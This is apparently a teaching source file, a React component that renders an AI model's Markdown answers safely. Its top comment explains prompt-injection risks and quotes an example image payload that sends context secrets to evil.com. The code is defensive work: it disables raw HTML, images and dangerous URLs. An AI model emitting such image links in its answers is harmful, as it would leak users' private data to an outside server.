"use client";

// Topic 6 — safe Markdown for model answers.
//
// The model answers in Markdown (**bold**, lists, ```code```). Without rendering the user sees
// raw asterisks. But model text is UNTRUSTED: it's influenced by the user and by tool results
// (prompt injection). Therefore:
//   • raw HTML is disabled (skipHtml): <script>, <img onerror>, <iframe> simply disappear;
//   • dangerous URLs (javascript:, data:) are stripped by react-markdown's defaultUrlTransform;
//   • IMAGES ARE DISABLED: ![](https://evil.com/?q=<secret from the context>) is a classic data
//     exfiltration channel. The browser itself makes a GET to a foreign server as soon as the image renders.
//     We show a plain link instead — a human makes the click, not the browser.
//   • links open in a new tab with rel="noopener noreferrer nofollow".
import { useRef, useState, type ComponentProps } from "react";
import ReactMarkdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";

type Props = { text: string; streaming?: boolean; className?: string };

export function Markdown({ text, streaming = false, className = "" }: Props) {
  return (
    <div className={`md ${streaming ? "md-streaming" : ""} ${className}`}>
      <ReactMarkdown remarkPlugins={[remarkGfm]} components={components} skipHtml>
        {streaming ? completeInline(text) : text}
      </ReactMarkdown>
    </div>
  );
}

/**
 * While streaming, Markdown is INCOMPLETE. An unclosed ```-block is not a problem: per CommonMark it
 * continues to the end of the text anyway (verified). The problem is inline markup: "This is **importa" arrived,
 * the user sees raw asterisks, and in the next chunk the text suddenly turns bold (a jump).
 * We temporarily close an open pair in the LAST line. After the stream we render as is.
 */
export function completeInline(text: string): string {
  const fences = text.match(/^\s*```/gm)?.length ?? 0;
  if (fences % 2 === 1) return text; // code is being written right now — asterisks and backticks are literal there
  const lastLine = text.slice(text.lastIndexOf("\n") + 1);
  if ((lastLine.match(/\*\*/g)?.length ?? 0) % 2 === 1) return `${text}**`;
  if ((lastLine.match(/`/g)?.length ?? 0) % 2 === 1) return `${text}\``;
  return text;
}

const components: Components = {
  a: ({ href, children }) => (
    <a href={href} target="_blank" rel="noopener noreferrer nofollow">
      {children}
    </a>
  ),
  // Not <img>: see the comment at the top. alt + address — the person decides whether to open it.
  img: ({ src, alt }) => (
    <a href={typeof src === "string" ? src : undefined} target="_blank" rel="noopener noreferrer nofollow">
      🖼 {alt || "зображення"}
    </a>
  ),
  pre: CodeBlock,
};

function CodeBlock({ children }: ComponentProps<"pre">) {
  const ref = useRef<HTMLPreElement>(null);
  return (
    <div className="md-code">
      <CopyButton getText={() => ref.current?.innerText ?? ""} className="md-code-copy" />
      <pre ref={ref}>{children}</pre>
    </div>
  );
}

/** "Copy" button with a "Copied" state. The Clipboard API works only from a click handler and only on https/localhost. */
export function CopyButton({
  getText,
  className = "",
  label = "Копіювати",
}: {
  getText: () => string;
  className?: string;
  label?: string;
}) {
  const [state, setState] = useState<"idle" | "done" | "fail">("idle");
  async function copy() {
    try {
      await navigator.clipboard.writeText(getText());
      setState("done");
    } catch {
      setState("fail");
    }
    setTimeout(() => setState("idle"), 1500);
  }
  return (
    <button type="button" onClick={copy} className={className} aria-live="polite">
      {state === "done" ? "Скопійовано" : state === "fail" ? "Не вдалося" : label}
    </button>
  );
}
